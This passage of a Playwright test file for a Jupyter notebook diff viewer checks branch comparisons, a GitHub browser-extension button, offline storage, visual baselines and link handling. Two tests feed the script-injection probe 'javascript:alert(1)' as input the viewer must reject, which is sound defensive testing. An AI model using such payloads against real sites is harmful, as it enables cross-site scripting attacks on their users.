  });
  await run({ hash, init: tokenInit, raw: rawFrom(history), api: viaCommits({ status: 'behind', total_commits: 0, commits: [], files: [] }), waitFor }, async ({ page }) => {
    const r = await diffPage(page);
    assert(/Couldn’t work out/.test(r.err) && /already merged/.test(r.detail), r);
  });
});

test('compare two branches: as they are, or only what one of them changed', () => run({
  hash: '#/compare/github/o/r/main...fix/dir/nb.ipynb', raw: rawFrom(history), api: prApi(), waitFor: '.diffview, .error-box', settle: 200,
}, async ({ page, requests }) => {
  let r = await diffPage(page);
  assert(/^2 modified, 1 removed/.test(r.sum) && !requests.some(u => /api\.github\.com/.test(u)), { r, requests });
  assert(r.links['Only what changed on fix'] === '#/compare/github/o/r/changes/main...fix/dir/nb.ipynb', r.links);
  await page.click('text=Only what changed on fix');
  await page.waitForFunction(() => /^1 modified \(2 unchanged\)/.test((document.querySelector('#d-summary') || {}).textContent || ''), null, { timeout: 5000 });
  r = await diffPage(page);
  assert(r.labels === 'main (1111111) to fix (3333333)' && /since it split from main/.test(r.note), r);
  assert(r.links['Compare the two as they are now'] === '#/compare/github/o/r/main...fix/dir/nb.ipynb', r.links);
}));

test('compare two branches: a long branch name does not widen the page on a phone', () => {
  const long = 'a-really-long-branch-name-that-somebody-made-up-for-a-fix';
  return run({ hash: `#/compare/github/o/r/main...${long}/dir/nb.ipynb`, raw: rawFrom({ ...history, [long]: history.fix }), viewport: { width: 360, height: 740 }, waitFor: '.diffview, .error-box', settle: 200 }, async ({ page }) => {
    const s = await state(page);
    assert(!s.err && !s.hscroll, s);
  });
});

test('extension: buttons on GitHub pages lead to the right diff', async () => {
  const script = fs.readFileSync(path.join(__dirname, '..', 'extension', 'content.js'), 'utf8');
  const html = '<!doctype html><body><span class="base-ref">main</span><span class="head-ref">ana:fix</span><div class="file-header" data-path="dir/my nb.ipynb"><div class="file-actions"></div></div><div data-file-path="lib.py"></div></body>';
  const sha = 'a'.repeat(40), shb = 'b'.repeat(40), root = 'https://nbview.org/compare/github/o/r/', file = '/dir/my%20nb.ipynb';
  const cases = [
    ['/o/r/pull/7/files', `${root}pull/7${file}`, 'Diff in nbview'],
    ['/o/r/pull/7/changes', `${root}pull/7${file}`, 'Diff in nbview'],
    [`/o/r/pull/7/files/${sha}..${shb}`, `${root}${sha}...${shb}${file}`, 'Diff in nbview'],
    [`/o/r/pull/7/changes/${sha}`, `${root}pull/7${file}`, 'Full PR diff in nbview'],
    ['/o/r/compare/main...feat/x', `${root}changes/main...feat%2Fx${file}`, 'Diff in nbview'],
    ['/o/r/compare/main...ana:fix', `${root}changes/main...ana%3Afix${file}`, 'Diff in nbview'],
    ['/o/r/compare/v1..v2', `${root}v1...v2${file}`, 'Diff in nbview'],
    ['/o/r/compare/fix', `${root}changes/HEAD...fix${file}`, 'Diff in nbview'],
    ['/o/r/compare/main..ana:fix', null],
    ['/o/r/pull/7', null],
  ];
  await run({ hash: '#/compare', other: u => (hostOf(u) === 'github.com' ? { body: html, type: 'text/html' } : null) }, async ({ page }) => {
    for (const [at, href, label] of cases) {
      await page.goto('https://github.com' + at);
      await page.evaluate(script);
      const got = await page.evaluate(() => [...document.querySelectorAll('.nbv-ext-btn')].map(a => [a.getAttribute('href'), a.textContent]));
      assert(href ? got.length === 1 && got[0][0] === href && got[0][1] === label : !got.length, { at, got });
    }
    // GitHub moves between pages without a reload: the button follows, and is not added twice.
    await page.goto('https://github.com/o/r/pull/7/files');
    await page.evaluate(script);
    await page.evaluate(() => { history.pushState({}, '', '/o/r/pull/8/files'); document.body.append(document.createElement('p')); });
    await page.waitForFunction(() => /pull\/8\//.test(document.querySelector('.nbv-ext-btn').href), null, { timeout: 3000 });
    assert(await page.evaluate(() => document.querySelectorAll('.nbv-ext-btn').length) === 1, 'duplicate buttons');
  });
});

test('compare: a changed plot is shown old against new, with its size', () => {
  const svg = (fill) => `<svg xmlns="http://www.w3.org/2000/svg" width="4" height="3"><rect width="4" height="3" fill="${fill}"/></svg>`;
  const withPlot = (fill) => ({
    nbformat: 4, nbformat_minor: 5, metadata: {},
    cells: [{ cell_type: 'code', source: 'plot()', metadata: {}, execution_count: 1,
      outputs: [{ output_type: 'display_data', metadata: {}, data: { 'image/svg+xml': svg(fill) } }] }],
  });
  const file = (name, body) => ({ name, mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(body)) });
  return run({ hash: '#/compare', settle: 300 }, async ({ page }) => {
    await page.click('#mode-files');
    await page.setInputFiles('#file-a', file('before.ipynb', withPlot('red')));
    await page.setInputFiles('#file-b', file('after.ipynb', withPlot('blue')));
    await page.click('#compare-go');
    await page.waitForSelector('.diffview');
    await page.click('#d-outputs');
    await page.waitForSelector('.imgdiff img');
    await page.waitForFunction(() => [...document.querySelectorAll('.imgmeta')].every(m => /\d+ x \d+/.test(m.textContent)), null, { timeout: 10000 });
    const r = await page.evaluate(() => ({
      sides: [...document.querySelectorAll('.imgside-head')].map(h => h.textContent),
      srcs: [...document.querySelectorAll('.imgdiff img')].map(i => i.getAttribute('src')),
      metas: [...document.querySelectorAll('.imgmeta')].map(m => m.textContent),
    }));
    assert(r.sides.join(' ') === 'before after', r);
    assert(r.srcs.length === 2 && r.srcs[0] !== r.srcs[1], 'both images should be present and different');
    assert(r.srcs[0].startsWith('data:image/svg+xml') && /red/.test(decodeURIComponent(r.srcs[0])) && /blue/.test(decodeURIComponent(r.srcs[1])), 'the images are the old and the new one');
    assert(r.metas.join(' ') === '4 x 3 4 x 3', r);
  });
});

test('offline: a saved notebook still reads with no network, and the home page can clear it', () => {
  const body = JSON.stringify(nb([md('saved text'), code('x = 1')]));
  let offline = false;
  return run({
    hash: '#/github/o/r/blob/main/a.ipynb', settle: 500,
    raw: () => offline ? { abort: true } : { body },
  }, async ({ page }) => {
    assert(await page.evaluate(() => document.querySelector('#cells').textContent.includes('saved text')), 'first load');
    await page.waitForTimeout(400);
    offline = true;
    await page.reload();
    await page.waitForSelector('#offline-note');
    const r = await page.evaluate(() => ({
      note: document.querySelector('#offline-note').textContent,
      cells: document.querySelector('#cells').textContent,
    }));
    assert(/saved in this browser/.test(r.note), r.note);
    assert(r.cells.includes('saved text'), 'the saved copy should render offline');
    await page.evaluate(() => { location.hash = '#/'; });
    await page.waitForSelector('#offline-home:not([hidden])');
    const line = await page.evaluate(() => document.querySelector('#offline-home').textContent);
    assert(/1 notebook saved in this browser/.test(line), line);
    await page.click('#offline-clear');
    await page.waitForFunction(() => document.querySelector('#offline-home').hidden === true);
    offline = false;
    await page.reload();
    await page.waitForSelector('#hero-form');
    assert(await page.evaluate(() => document.querySelector('#offline-home').hidden === true && document.querySelector('#offline-home').textContent === ''), 'cleared for good');
  });
});

// Visual baselines: a page is screenshotted and compared with a committed screenshot by the average colour of
// blocks, so a changed layout, colour or missing output fails while a different font rasteriser does not.
// Regenerate after a deliberate change: UPDATE_VISUAL=1 npm test -- "visual" (then commit tests/visual/*.png).
const VIS_DIR = path.join(__dirname, 'visual');

async function checkVisual(name, screenshot) {
  const base = path.join(VIS_DIR, name + '.png');
  if (process.env.UPDATE_VISUAL) {
    fs.mkdirSync(VIS_DIR, { recursive: true });
    fs.writeFileSync(base, screenshot);
    return;
  }
  if (!fs.existsSync(base)) throw new Error(`no baseline for ${name}; run UPDATE_VISUAL=1 npm test -- "visual" and commit tests/visual/${name}.png`);
  const d = shots.compare(shots.signature(shots.decodePng(fs.readFileSync(base))), shots.signature(shots.decodePng(screenshot)));
  // Two screenshots of the same build on the same machine are identical; the margin is for another machine's font
  // rasteriser, which moves a text block by a shade. A moved heading or a recoloured title is several times this.
  if (d.mean <= 2 && d.worst <= 12) return;
  fs.mkdirSync(OUT, { recursive: true });
  fs.writeFileSync(path.join(OUT, `visual-${name}.png`), screenshot);
  throw new Error(`the ${name} page changed: mean difference ${d.mean.toFixed(2)}, worst block ${d.worst.toFixed(1)} at ${d.at}; compare tests/out/visual-${name}.png with tests/visual/${name}.png`);
}

const visual = (name, opts) => run({ viewport: { width: 1100, height: 800 }, ...opts }, async ({ page }) => {
  await page.evaluate(() => document.fonts.ready);
  await page.waitForTimeout(250);
  await checkVisual(name, await page.screenshot());
});

const VIS_NB = nb([
  md('# Reading a notebook\n\nA paragraph with **bold text**, `inline code` and a [link](https://example.com).\n\n- first item\n- second item'),
  code('print(42)\nx = 1  # ' + 'long line '.repeat(30), [{ output_type: 'stream', name: 'stdout', text: ['42\n'] }]),
  md('| name | value |\n| --- | --- |\n| alpha | 1 |\n| beta | 2 |'),
]);

test('visual: the home page', () => visual('home', { hash: '#/', settle: 400 }));
test('visual: a notebook page', () => visual('notebook', { hash: H, raw: () => ({ body: JSON.stringify(VIS_NB) }), settle: 700 }));
test('visual: a folder listing', () => visual('folder', {
  hash: '#/github/o/r/tree/main', settle: 500,
  api: u => (/\/contents\//.test(u) ? { body: [
    { name: 'dir', path: 'dir', type: 'dir', sha: 'a' },
    { name: 't.ipynb', path: 't.ipynb', type: 'file', size: 2048, sha: 'b' },
    { name: 'README.md', path: 'README.md', type: 'file', size: 1200, sha: 'c' },
  ] } : null),
}));

test('notebook index: every notebook in the repo, from one tree request', () => {
  const tree = {
    truncated: false,
    tree: [
      { path: 'b.ipynb', type: 'blob', size: 2048 },
      { path: 'dir/a.ipynb', type: 'blob', size: 1024 },
      { path: 'README.md', type: 'blob', size: 10 },
      { path: 'dir', type: 'tree' },
    ],
  };
  let requests = [];
  return run({
    hash: '#/github/o/r/notebooks/main', settle: 400,
    api: u => { requests.push(u); return /git\/trees\/main\?recursive=1/.test(u) ? { body: tree } : null; },
  }, async ({ page }) => {
    await page.waitForSelector('.listing .entry');
    const r = await page.evaluate(() => ({
      names: [...document.querySelectorAll('.listing .entry .name')].map(n => n.textContent),
      hrefs: [...document.querySelectorAll('.listing .entry a')].map(a => a.getAttribute('href')),
      count: document.querySelector('.count').textContent,
      title: document.title,
    }));
    assert(r.names.join(' ') === 'b.ipynb dir/a.ipynb', r);
    assert(r.hrefs.every(h => /^#\/github\/o\/r\/blob\/main\//.test(h)), r.hrefs);
    assert(/2 notebooks/.test(r.count) && /ordered by path/.test(r.count), r.count);
    assert(/2 notebooks in o\/r/.test(r.title), r.title);
    assert(requests.filter(u => /git\/trees/.test(u)).length === 1, requests);
    // A last-commit date costs one request per notebook, which would spend the signed-out allowance on one visit: the
    // list must ask for none at all.
    assert(!requests.some(u => /\/commits\?/.test(u)), requests);
  });
});

// The tree carries no dates, so with a token the index asks for each notebook's newest commit and orders the list by
// it. One request per notebook is affordable signed in (5,000 an hour) and not signed out (60), which is why the test
// above still counts a single request in total.
test('notebook index: with a token, last-commit dates order the list newest first', () => {
  const tree = {
    truncated: false,
    tree: [
      { path: 'old.ipynb', type: 'blob', size: 1024 },
      { path: 'new.ipynb', type: 'blob', size: 2048 },
      { path: 'mid.ipynb', type: 'blob', size: 4096 },
      { path: 'README.md', type: 'blob', size: 10 },
    ],
  };
  const dates = { 'old.ipynb': '2024-03-01T10:00:00Z', 'new.ipynb': '2026-05-04T08:00:00Z', 'mid.ipynb': '2025-01-02T09:00:00Z' };
  return run({
    hash: '#/github/o/r/notebooks/main', settle: 500,
    init: `localStorage.setItem('nbv.token', JSON.stringify('ghp_testtoken'))`,
    api: u => {
      const url = decodeURIComponent(u);
      if (/^https:\/\/api\.github\.com\/user$/.test(u)) return { body: { login: 'octo' } };
      if (/git\/trees\/main\?recursive=1/.test(u)) return { body: tree };
      const m = url.match(/\/commits\?path=([^&]+)/);
      if (!m) return null;
      return { body: dates[m[1]] ? [{ sha: 'abc', commit: { message: 'm', committer: { date: dates[m[1]] } } }] : [] };
    },
  }, async ({ page, requests }) => {
    await page.waitForSelector('.listing .entry');
    const r = await page.evaluate(() => ({
      names: [...document.querySelectorAll('.listing .entry .name')].map(n => n.textContent),
      when: [...document.querySelectorAll('.listing .entry time')].map(t => [t.getAttribute('datetime'), t.textContent]),
      sizes: [...document.querySelectorAll('.listing .entry .size')].map(s => s.textContent),
      count: document.querySelector('.count').textContent,
    }));
    assert(r.names.join(' ') === 'new.ipynb mid.ipynb old.ipynb', r.names);
    assert(r.when.length === 3, r.when);
    assert(r.when[0][0] === dates['new.ipynb'] && r.when[1][0] === dates['mid.ipynb'] && r.when[2][0] === dates['old.ipynb'], r.when);
    assert(r.when.every(([, text]) => text.trim().length > 3), r.when);
    assert(/3 notebooks in this repository, newest first/.test(r.count), r.count);
    assert(/2\.0 KB/.test(r.sizes[0]) && /1\.0 KB/.test(r.sizes[2]), r.sizes);
    const history = requests.filter(u => /\/commits\?/.test(u));
    assert(history.length === 3, history);
    assert(!history.some(u => /README/.test(u)), history);
  });
});

// A refused history request (the rate limit, a revoked token) would repeat on every remaining file, so the first one
// ends the attempt and the page keeps the list it already has.
test('notebook index: a refused date lookup leaves the path order instead of an error', () => {
  const tree = {
    truncated: false,
    tree: Array.from({ length: 8 }, (_, i) => ({ path: `n${i}.ipynb`, type: 'blob', size: 100 })),
  };
  return run({
    hash: '#/github/o/r/notebooks/main', settle: 500,
    init: `localStorage.setItem('nbv.token', JSON.stringify('ghp_testtoken'))`,
    api: u => {
      if (/^https:\/\/api\.github\.com\/user$/.test(u)) return { body: { login: 'octo' } };
      if (/git\/trees\/main\?recursive=1/.test(u)) return { body: tree };
      if (/\/commits\?/.test(u)) return { status: 403, headers: { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': String(Math.floor(Date.now() / 1000) + 600) } };
      return null;
    },
  }, async ({ page, requests }) => {
    await page.waitForSelector('.listing .entry');
    const r = await page.evaluate(() => ({
      names: [...document.querySelectorAll('.listing .entry .name')].map(n => n.textContent),
      count: document.querySelector('.count').textContent,
      hint: (document.querySelector('.hint') || {}).textContent || '',
      err: (document.querySelector('.error-box h1') || {}).textContent || null,
    }));
    assert(r.names.join(' ') === 'n0.ipynb n1.ipynb n2.ipynb n3.ipynb n4.ipynb n5.ipynb n6.ipynb n7.ipynb', r.names);
    assert(/ordered by path/.test(r.count), r.count);
    assert(/didn’t return last-commit dates/.test(r.hint), r.hint);
    assert(!r.err, r.err);
    const history = requests.filter(u => /\/commits\?/.test(u));
    assert(history.length > 0 && history.length <= 5, history);
  });
});

test('compare two local files', () => run({ hash: '#/compare', settle: 300 }, async ({ page }) => {
  await page.click('#mode-files');
  assert(await page.evaluate(() => document.querySelector('#compare-go').disabled), 'button should start disabled');
  const file = (name, body) => ({ name, mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(body)) });
  await page.setInputFiles('#file-a', file('before.ipynb', oldNb));
  await page.setInputFiles('#file-b', file('after.ipynb', newNb));
  await page.click('#compare-go');
  await page.waitForSelector('.diffview');
  const r = await page.evaluate(() => ({ sum: document.querySelector('#d-summary').textContent, labels: document.querySelector('.dlabels').textContent }));
  assert(/2 modified, 1 added, 1 removed/.test(r.sum) && r.labels === 'before.ipynb to after.ipynb', r);
  await page.click('#d-swap-sides');
  const swapped = await page.evaluate(() => ({ labels: document.querySelector('.dlabels').textContent, title: document.querySelector('.nb-title').textContent, hash: decodeURIComponent(location.hash) }));
  assert(swapped.labels === 'after.ipynb to before.ipynb' && swapped.hash === '#/compare', swapped);
  assert(swapped.title === 'after.ipynb and before.ipynb', swapped.title);
}));

test('compare a link with a local file: the link is the original, and there is no address to share', () => run({
  hash: '#/compare', settle: 300, raw: () => ({ body: JSON.stringify(oldNb) }),
}, async ({ page }) => {
  const file = (name, body) => ({ name, mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(body)) });
  await page.click('#mode-mixed');
  const panel = await page.evaluate(() => ({ mixed: !document.querySelector('#panel-mixed').hidden, links: document.querySelector('#panel-links').hidden, files: document.querySelector('#panel-files').hidden, pressed: document.querySelector('#mode-mixed').getAttribute('aria-pressed') }));
  assert(panel.mixed && panel.links && panel.files && panel.pressed === 'true', panel);
  await page.fill('#link-mixed', 'https://github.com/alice/one/blob/main/nb.ipynb');
  await page.setInputFiles('#file-mixed', file('after.ipynb', newNb));
  await page.press('#link-mixed', 'Enter');
  await page.waitForSelector('.diffview');
  const r = await page.evaluate(() => ({ labels: document.querySelector('.dlabels').textContent, sum: document.querySelector('#d-summary').textContent, hash: decodeURIComponent(location.hash), links: [...document.querySelectorAll('.toolbar a')].map(a => a.textContent), swap: !!document.querySelector('#d-swap-sides') }));
  assert(r.labels === 'alice/one@main to after.ipynb' && /2 modified, 1 added, 1 removed/.test(r.sum), r);
  assert(r.hash === '#/compare' && r.links.join() === 'New comparison' && r.swap, r);
  await page.click('#d-swap-sides');
  const swapped = await page.evaluate(() => ({ labels: document.querySelector('.dlabels').textContent, title: document.querySelector('.nb-title').textContent, hash: decodeURIComponent(location.hash) }));
  assert(swapped.labels === 'after.ipynb to alice/one@main' && swapped.hash === '#/compare', swapped);
  assert(swapped.title === 'after.ipynb and nb.ipynb', swapped.title);
}));

test('compare one of each asks for the side that is missing', () => run({ hash: '#/compare', settle: 300 }, async ({ page, requests }) => {
  const file = { name: 'local.ipynb', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(newNb)) };
  const msg = () => page.evaluate(() => ({ text: document.querySelector('#compare-msg').textContent, shown: !document.querySelector('#compare-msg').hidden }));
  await page.click('#mode-mixed');
  await page.fill('#link-mixed', 'https://github.com/alice/one/blob/main/nb.ipynb');
  await page.click('#compare-mixed');
  await page.waitForTimeout(100);
  const noFile = await msg();
  assert(noFile.shown && /Choose or drop an \.ipynb file/.test(noFile.text), noFile);
  await page.setInputFiles('#file-mixed', file);
  await page.fill('#link-mixed', '');
  await page.click('#compare-mixed');
  await page.waitForTimeout(100);
  const noLink = await msg();
  assert(noLink.shown && /Paste a notebook link/.test(noLink.text), noLink);
  assert(!requests.length, requests);
}));

test('compare: switching tabs keeps the files already picked', () => run({ hash: '#/compare', settle: 300 }, async ({ page }) => {
  const file = (name, body) => ({ name, mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(body)) });
  await page.click('#mode-files');
  await page.setInputFiles('#file-a', file('before.ipynb', oldNb));
  await page.click('#mode-links');
  await page.click('#mode-mixed');
  await page.setInputFiles('#file-mixed', file('after.ipynb', newNb));
  await page.click('#mode-files');
  const r = await page.evaluate(() => ({ a: document.querySelector('#name-a').textContent, disabled: document.querySelector('#compare-go').disabled }));
  assert(/before\.ipynb/.test(r.a) && r.disabled, r);
  await page.click('#mode-mixed');
  assert(await page.evaluate(() => /after\.ipynb/.test(document.querySelector('#name-mixed').textContent)), 'the one-of-each pick was lost');
  await page.click('#mode-files');
  await page.setInputFiles('#file-b', file('after.ipynb', newNb));
  await page.click('#compare-go');
  await page.waitForSelector('.diffview');
  const after = await page.evaluate(() => ({ labels: document.querySelector('.dlabels').textContent, sum: document.querySelector('#d-summary').textContent }));
  assert(after.labels === 'before.ipynb to after.ipynb' && /2 modified, 1 added, 1 removed/.test(after.sum), after);
}));

test('compare: a Colab or Drive link says it needs a sign-in, without a request', async () => {
  const drive = 'https://colab.research.google.com/drive/1R_YO2Tc2GH6Nf0bVfdqxabi5sR_xzgln?authuser=1';
  const l = (a, b) => `#/compare/links/${encodeURIComponent(a)}/${encodeURIComponent(b)}`;
  await run({ hash: l(drive, rawOf('alice', 'one', 'main', 'nb.ipynb')), raw: twoRepos, settle: 300 }, async ({ page, requests }) => {
    const s = await state(page);
    assert(/Google Drive and Colab files can’t be opened/.test(s.err), s);
    assert(/Google sign-in/.test(s.errText) && !requests.some(u => /google\.com/.test(u)), s.errText);
  });
  await run({ hash: '#/compare', settle: 300 }, async ({ page, requests }) => {
    const file = { name: 'local.ipynb', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(newNb)) };
    await page.click('#mode-mixed');
    await page.fill('#link-mixed', drive);
    await page.setInputFiles('#file-mixed', file);
    await page.click('#compare-mixed');
    await page.waitForTimeout(200);
    const r = await page.evaluate(() => ({ msg: document.querySelector('#compare-msg').textContent, shown: !document.querySelector('#compare-msg').hidden }));
    assert(r.shown && /Google sign-in/.test(r.msg), r);
    assert(!requests.some(u => /google\.com/.test(u)), requests);
  });
});

test('compare: a file that is not a notebook is reported, not crashed on', () => run({ hash: '#/compare', settle: 300 }, async ({ page }) => {
  await page.click('#mode-files');
  await page.setInputFiles('#file-a', { name: 'a.ipynb', mimeType: 'application/json', buffer: Buffer.from('not json') });
  await page.setInputFiles('#file-b', { name: 'b.ipynb', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(good)) });
  await page.click('#compare-go');
  await page.waitForTimeout(200);
  assert(await page.evaluate(() => !document.querySelector('#compare-msg').hidden && /isn\u2019t valid JSON/.test(document.querySelector('#compare-msg').textContent)), 'no message');
}));

const rawOf = (o, r, ref, path) => `https://raw.githubusercontent.com/${o}/${r}/${ref}/${path}`;
const twoRepos = u => ({ body: JSON.stringify(u.includes('/alice/') ? oldNb : newNb) });

test('compare two notebooks by link: different repos, shorthand and swap', () => run({
  hash: '#/compare/links/' + encodeURIComponent(rawOf('alice', 'one', 'main', 'a/nb.ipynb')) + '/' + encodeURIComponent(rawOf('bob', 'two', 'dev', 'b/nb.ipynb')),
  raw: twoRepos, settle: 400,
}, async ({ page }) => {
  const r = await page.evaluate(() => ({ labels: document.querySelector('.dlabels').textContent, sum: document.querySelector('#d-summary').textContent, title: document.querySelector('.nb-title').textContent, links: [...document.querySelectorAll('.toolbar a')].map(a => [a.textContent, a.getAttribute('href')]) }));
  assert(r.labels === 'alice/one@main to bob/two@dev' && /2 modified, 1 added, 1 removed/.test(r.sum) && r.title === 'nb.ipynb', r);
  const openA = r.links.find(l => l[0] === 'Open original'), openB = r.links.find(l => l[0] === 'Open modified'), swap = r.links.find(l => l[0] === 'Swap sides');
  assert(openA[1] === '#/github/alice/one/blob/main/a/nb.ipynb' && openB[1] === '#/github/bob/two/blob/dev/b/nb.ipynb', r.links);
  assert(decodeURIComponent(swap[1]).startsWith('#/compare/links/' + rawOf('bob', 'two', 'dev', 'b/nb.ipynb')), swap);
}));

test('compare by link: the form accepts GitHub links, raw links, shorthand and plain URLs', async () => {
  const cases = [
    ['https://github.com/alice/one/blob/main/a/nb.ipynb', 'alice/one/a/nb.ipynb', rawOf('alice', 'one', 'main', 'a/nb.ipynb'), rawOf('alice', 'one', 'HEAD', 'a/nb.ipynb')],
    ['https://raw.githubusercontent.com/alice/one/v1/nb.ipynb', 'https://example.com/x/nb.ipynb', rawOf('alice', 'one', 'v1', 'nb.ipynb'), 'https://example.com/x/nb.ipynb'],
    ['https://nbviewer.org/github/alice/one/blob/main/nb.ipynb', 'github.com/bob/two/blob/dev/nb.ipynb', rawOf('alice', 'one', 'main', 'nb.ipynb'), rawOf('bob', 'two', 'dev', 'nb.ipynb')],
  ];
  for (const [a, b, wantA, wantB] of cases) {
    await run({ hash: '#/compare', settle: 300, raw: twoRepos, other: u => (hostOf(u) === 'example.com' ? { body: JSON.stringify(newNb) } : null) }, async ({ page }) => {
      await page.fill('#link-a', a); await page.fill('#link-b', b);
      await page.click('#links-form button[type="submit"]');
      await page.waitForSelector('.diffview');
      const hash = await page.evaluate(() => decodeURIComponent(location.hash));
      assert(hash === `#/compare/links/${wantA}/${wantB}`, { a, b, hash });
    });
  }
});

test('compare by link: unusable input is explained on the form', async () => {
  const bad = [['', 'alice/one/a.ipynb', /Enter a notebook link/i], ['https://github.com/alice/one', 'alice/one/a.ipynb', /repo or folder/], ['ftp://example.com/a.ipynb', 'alice/one/a.ipynb', /isn\u2019t a GitHub notebook link/], ['javascript:alert(1)', 'alice/one/a.ipynb', /isn\u2019t a GitHub notebook link/]];
  for (const [a, b, re] of bad) {
    await run({ hash: '#/compare', settle: 300 }, async ({ page, requests }) => {
      await page.fill('#link-a', a); await page.fill('#link-b', b);
      await page.click('#links-form button[type="submit"]');
      const r = await page.evaluate(() => ({ msg: document.querySelector('#compare-msg').textContent, shown: !document.querySelector('#compare-msg').hidden, hash: location.hash }));
      assert(r.shown && re.test(r.msg) && r.hash === '#/compare' && !requests.length, { a, r });
    });
  }
});

test('compare by link: unreachable and missing notebooks give clear messages', async () => {
  const l = (a, b) => `#/compare/links/${encodeURIComponent(a)}/${encodeURIComponent(b)}`;
  await run({ hash: l(rawOf('alice', 'one', 'main', 'nb.ipynb'), rawOf('bob', 'two', 'main', 'gone.ipynb')), raw: u => (u.includes('/bob/') ? { status: 404, body: 'Not Found', type: 'text/plain' } : twoRepos(u)), settle: 300 }, async ({ page }) => {
    const s = await state(page); assert(/Not found: bob\/two@main/.test(s.err), s);
  });
  await run({ hash: l(rawOf('alice', 'one', 'main', 'nb.ipynb'), 'https://blocked.example/nb.ipynb'), raw: twoRepos, other: () => ({ abort: true }), settle: 300 }, async ({ page }) => {
    const s = await state(page); assert(/Couldn\u2019t load blocked\.example/.test(s.err) && /CORS/.test(s.errText), s);
  });
  await run({ hash: l('javascript:alert(1)', rawOf('alice', 'one', 'main', 'nb.ipynb')), raw: twoRepos, settle: 300 }, async ({ page, requests }) => {
    const s = await state(page); assert(/Unsupported link/.test(s.err) && !requests.some(u => /^javascript:/i.test(u)), s);
  });
});

test('compare dialog: a different notebook (and not both fields at once)', () => run({ hash: '#/github/alice/one/blob/main/t.ipynb', raw: twoRepos, settle: 400 }, async ({ page }) => {
  await page.click('#compare-btn');
  await page.fill('#compare-base', 'dev'); await page.fill('#compare-other', 'bob/two/b/nb.ipynb');
  await page.click('#compare-form button[type="submit"]');
  assert(await page.evaluate(() => document.querySelector('#compare-dialog').open && /only one/.test(document.querySelector('#compare-error').textContent)), 'both fields accepted');
  await page.fill('#compare-base', '');
  await page.click('#compare-form button[type="submit"]');
  await page.waitForSelector('.diffview');
  const hash = await page.evaluate(() => decodeURIComponent(location.hash));
  assert(hash === `#/compare/links/${rawOf('bob', 'two', 'HEAD', 'b/nb.ipynb')}/${rawOf('alice', 'one', 'main', 't.ipynb')}`, hash);
}));

const GID = '0123abcd0123abcd0123abcd0123abcd', REV1 = '1'.repeat(40), REV2 = '2'.repeat(40);
const gistRaw = rev => `https://gist.githubusercontent.com/someone/${GID}/raw/${rev}/nb.ipynb`;
const gistApi = u => {
  const p = new URL(u).pathname;
  if (p === `/gists/${GID}`) return { body: JSON.stringify({ files: { 'nb.ipynb': { filename: 'nb.ipynb', raw_url: gistRaw(REV2) } } }) };
  if (p === `/gists/${GID}/${REV1}`) return { body: JSON.stringify({ files: { 'nb.ipynb': { filename: 'nb.ipynb', raw_url: gistRaw(REV1) } } }) };
  if (p === `/gists/${GID}/commits`) return { body: JSON.stringify([{ version: REV2, committed_at: '2026-10-02T00:00:00Z', change_status: { additions: 3, deletions: 1 } }, { version: REV1, committed_at: '2026-10-01T00:00:00Z' }]) };
  return null;
};
const gistHosts = u => (hostOf(u) === 'gist.githubusercontent.com' ? { body: JSON.stringify(u.includes(REV1) ? oldNb : newNb) } : null);

test('compare with a gist: gist link vs a GitHub notebook', () => run({ hash: '#/compare', settle: 300, api: gistApi, other: gistHosts, raw: () => ({ body: JSON.stringify(oldNb) }) }, async ({ page }) => {
  await page.fill('#link-a', `https://gist.github.com/someone/${GID}`); await page.fill('#link-b', 'alice/one/nb.ipynb');
  await page.click('#links-form button[type="submit"]');
  await page.waitForSelector('.diffview');
  const r = await page.evaluate(() => ({ hash: decodeURIComponent(location.hash), labels: document.querySelector('.dlabels').textContent, sum: document.querySelector('#d-summary').textContent }));
  assert(r.hash.startsWith(`#/compare/links/gist:${GID}/`) && r.labels === `gist ${GID.slice(0, 7)} to alice/one@HEAD` && /modified/.test(r.sum), r);
}));

test('compare a gist with an earlier revision of itself', () => run({ hash: '#/url/' + encodeURIComponent(gistRaw(REV2)), settle: 400, api: gistApi, other: gistHosts }, async ({ page }) => {
  await page.click('#compare-btn');
  assert(await page.evaluate(() => /revision of this gist/.test(document.querySelector('#compare-base-label').textContent)), 'dialog not in gist mode');    await page.waitForSelector('.commit-item');
    assert(await page.evaluate(() => document.querySelectorAll('.commit-item').length === 2), 'revision list');
  await page.click('.commit-row:nth-child(2) .commit-item');
  await page.click('#compare-form button[type="submit"]');
  await page.waitForSelector('.diffview');
  const r = await page.evaluate(() => ({ hash: decodeURIComponent(location.hash), sum: document.querySelector('#d-summary').textContent }));
  assert(r.hash === `#/compare/links/gist:${GID}@${REV1}/${gistRaw(REV2)}` && /2 modified/.test(r.sum), r);
}));

test('compare from a local notebook: the open file is the original, pick the second', () => run({ hash: '', settle: 300 }, async ({ page }) => {
  const file = (name, body) => ({ name, mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(body)) });
  await page.setInputFiles('#file-input', file('mine.ipynb', oldNb));
  await page.waitForSelector('#compare-seed-btn');
  await page.click('#compare-seed-btn');
  await page.waitForSelector('#panel-files:not([hidden])');
  assert(await page.evaluate(() => /mine\.ipynb/.test(document.querySelector('#name-a').textContent) && document.querySelector('#compare-go').disabled), 'first file not prefilled');
  await page.setInputFiles('#file-b', file('theirs.ipynb', newNb));
  await page.click('#compare-go');
  await page.waitForSelector('.diffview');
  const r = await page.evaluate(() => ({ labels: document.querySelector('.dlabels').textContent, sum: document.querySelector('#d-summary').textContent }));
  assert(r.labels === 'mine.ipynb to theirs.ipynb' && /2 modified, 1 added, 1 removed/.test(r.sum), r);
}));

test('compare from a notebook opened by URL: the link is prefilled', () => run({ hash: '#/url/' + encodeURIComponent('https://example.com/a/nb.ipynb'), other: u => (hostOf(u) === 'example.com' ? { body: JSON.stringify(u.includes('/b/') ? newNb : oldNb) } : null), settle: 400 }, async ({ page }) => {
  await page.click('#compare-seed-btn');
  await page.waitForSelector('#link-a');
  assert(await page.evaluate(() => document.querySelector('#link-a').value === 'https://example.com/a/nb.ipynb'), 'link not prefilled');
  await page.fill('#link-b', 'https://example.com/b/nb.ipynb');
  await page.click('#links-form button[type="submit"]');
  await page.waitForSelector('.diffview');
